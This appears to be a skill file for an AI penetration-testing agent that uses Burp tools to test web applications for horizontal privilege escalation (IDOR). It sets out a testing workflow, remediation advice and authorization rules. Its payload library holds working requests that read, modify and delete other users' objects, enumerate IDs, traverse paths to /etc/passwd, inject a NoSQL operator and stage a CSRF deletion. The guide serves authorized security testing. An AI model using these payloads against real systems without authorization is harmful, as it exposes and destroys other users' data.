---
skill: horizontal-privilege-escalation
name: Horizontal Privilege Escalation Testing
version: 1.0.0
category: authorization
severity: critical
owasp: [A01:2021]
cwe: [CWE-639, CWE-639]
tags: [vapt, authz, idor, horizontal, cross-user]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, test_user_a, test_user_b, object_ids_a, object_ids_b]
outputs: [findings.json, poc/, evidence/]
---

# Horizontal Privilege Escalation

## Purpose
Detect cross-user access — the same role, different user — where an
attacker can access another user's objects (IDOR, cross-user object
reference).

## When to Use
- Any endpoint with object ID in URL/body/query.
- Any authenticated endpoint returning user-scoped data.
- Any `PUT`/`DELETE`/`PATCH` on user-owned objects.
- Any GraphQL query/mutation.
- Any WebSocket message with object ID.
- Any `download`/`export`/`print` endpoint.

## Preconditions & Signals
- Objects have numeric IDs (`/api/user/1`).
- Objects have UUIDs but returned in lists or guessed.
- Ownership is derived from URL/body, not session.
- Endpoints return 200 vs 403/404 differences.
- `?id=`, `?user=`, `?owner=`, `?account=`, `?file=` params.

## Agent Workflow
1. **Map objects** — enumerate endpoints that reference objects.
2. **Create test accounts** — user A and user B (both same role).
3. **Create owned objects** — as A, create object `OA`; as B, create
   object `OB`; record IDs.
4. **Baseline** — A accesses `OA` (200), B accesses `OB` (200).
5. **Cross-access** — A requests `OB` via:
   - URL: `/api/object/<OB>`
   - Body: `{"id": "<OB>"}`
   - Query: `?id=<OB>`
   - Header: `X-Object-Id: <OB>`
   - GraphQL: `query { object(id: "<OB>") { ... } }`
6. **Check response**: does A get B's data? (200 with B's object =
   IDOR.)
7. **Test write** — A `PUT`/`PATCH`/`DELETE` B's object:
   - Change content
   - Change ownership
   - Delete
   - Read after write (did it succeed?)
8. **Test listing** — does A's list endpoint leak B's objects?
9. **Test search/filter** — does A's search return B's objects?
10. **Test export/print** — A exports B's object?
11. **Test batch/bulk** — send `[OB, OA]` in one request; check if
    partial authz.
12. **Test ID pattern** — if numeric, enumerate:
    - `id=1..N`
    - negative IDs (`id=-1`)
    - zero (`id=0`)
    - very large IDs
13. **Test indirect references** — filename, path, token:
    - `/files/<other_filename>`
    - `/download?path=/other/user/file`
    - `?token=<other_user_token>`
14. **Test UUID leak** — if UUID, check if leaked in:
    - List endpoints (other users' objects)
    - Error messages
    - Referer headers
    - XHR responses
15. **Confirm** — A sees B's data (read, write, delete).
16. **Evidence** — both requests, both users, object IDs, response
    bodies.

## Payload Library

**Basic IDOR — read**
```http
GET /api/users/2 HTTP/1.1
Cookie: session=A_SESSION
Authorization: Bearer A_TOKEN
```
(Where user 2 is B.)

**Basic IDOR — write**
```http
PATCH /api/users/2 HTTP/1.1
Cookie: session=A_SESSION
Content-Type: application/json

{"bio":"pwned"}
```

**Basic IDOR — delete**
```http
DELETE /api/users/2 HTTP/1.1
Cookie: session=A_SESSION
```

**Numeric enumeration**
```
GET /api/orders/1
GET /api/orders/2
...
GET /api/orders/1000
```
(Use Intruder with a numeric payload list — cap at reasonable N.)

**Negative / zero / large IDs**
```
GET /api/orders/-1
GET /api/orders/0
GET /api/orders/999999999
GET /api/orders/2147483647
```

**UUID leak probes**
```
Check list endpoints for other UUIDs:
GET /api/orders  -> look for UUIDs not belonging to A

Check error messages:
GET /api/orders/<invalid>  -> does error leak UUID?

Check XHR responses:
Any endpoint returning user references
```

**GraphQL IDOR**
```graphql
query {
  user(id: "2") { email password }
  order(id: "OB_ID") { items total }
}
```

**GraphQL mutation IDOR**
```graphql
mutation {
  updateOrder(id: "OB_ID", status: "cancelled") { id }
}
```

**Batch/bulk**
```json
{"ids": [1, 2, 3, 4, 5]}
```
Check response: does each return data? Are there per-item authz checks?

**Filter bypass**
```
?user_id=2
?owner_id=2
?account=2
?customer_id=2
?uid=2
?id=2
?object_id=2
```

**Path traversal — file access**
```
GET /files/../../users/2/secret.txt
GET /api/files?path=/users/2/secret.txt
GET /api/files?name=../../etc/passwd
```

**Token leak**
```
GET /download?token=<B_TOKEN>
GET /files?token=<B_TOKEN>
```

**Header-based IDOR**
```http
X-User-Id: 2
X-Object-Id: 2
X-Account-Id: 2
```

**Cookie-based IDOR**
```http
Cookie: user_id=2
Cookie: owner=2
```

**ID in JSON body (nested)**
```json
{"user":{"id":2},"action":"read"}
{"order":{"id":OB_ID},"note":"x"}
```

**ID in GraphQL variables**
```json
{
  "query": "query($id: ID!){ order(id: $id){ id total } }",
  "variables": {"id": "OB_ID"}
}
```

**ID in WebSocket**
```json
{"type":"subscribe","channel":"order:OB_ID"}
```

**ID in URL fragment**
```
https://target.example/app#/orders/OB_ID
```

**ID in multipart**
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="user_id"

2
--x
Content-Disposition: form-data; name="file"; filename="a.txt"

...
--x--
```

**ID in query + duplicate**
```
GET /api/order?id=OA_ID&id=OB_ID
```

**ID array / JSON**
```json
{"id":["OA_ID","OB_ID"]}
```

**ID as object / NoSQL**
```json
{"id": {"$ne": null}}
```

**ID as boolean / type confusion**
```json
{"id": true}
{"id": "OA_ID"}
```

**CSRF + IDOR combo**
```html
<form action="https://target/api/orders/OB_ID" method="POST">
  <input name="_method" value="DELETE">
</form>
```
(Victim user B visits attacker page; victim's session deletes OB.)
Cross-ref CSRF skill.

## Detection & Validation
| Signal | Meaning |
|---|---|
| A receives 200 with B's object | Horizontal escalation confirmed |
| A can modify/delete B's object | Confirmed, high impact |
| A's list returns B's objects | Confirmed |
| A's search returns B's objects | Confirmed |
| A's batch includes B's objects | Confirmed |
| A receives 404 (not 403) for B's object | Possible info leak (404 vs 403) |
| A receives 403 for B's object | Properly protected |

## False Positives
- Object is genuinely shared (public, team, etc.).
- Object is A's own (double-check IDs).
- 404 indicates not found — check with an existing ID.
- Object requires CSRF token and token missing → check with token.
- WAF blocks ID enumeration.

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate object endpoints
  and object references.
- `send_http1_request` with A's session + B's object ID.
- `set_active_editor_contents` for Repeater; use with Intruder via
  `set_task_execution_engine_state` for ID enumeration.
- Maintain separate cookie jars for A and B.
- Compare responses to identify data leak.

## Reporting
Endpoint, method, A's session, B's object ID, response body showing B's
data, impact (cross-user data disclosure, cross-user modification),
CVSS.

## Remediation
- Enforce object-level authz on every request.
- Check `object.owner_id == current_user.id` (or equivalent).
- Do not rely on UI hiding — server must enforce.
- Use indirect references (UUID) as defense-in-depth, not primary
  authz.
- Consistent error responses (404 for both not-found and not-authorized).
- Log and alert on cross-user access attempts.
- For batch endpoints, enforce per-item authz.

## Safety & Rules
- Authorized scope only.
- Use test accounts provided by client (A and B).
- Do not access real user data.
- Do not modify real user objects.
- Stop at proof.
- Clean up test objects.
- Log every request.

## References
- OWASP ASVS V4.1
- CWE-639
- OWASP: "Insecure Direct Object References"
- PortSwigger: "IDOR"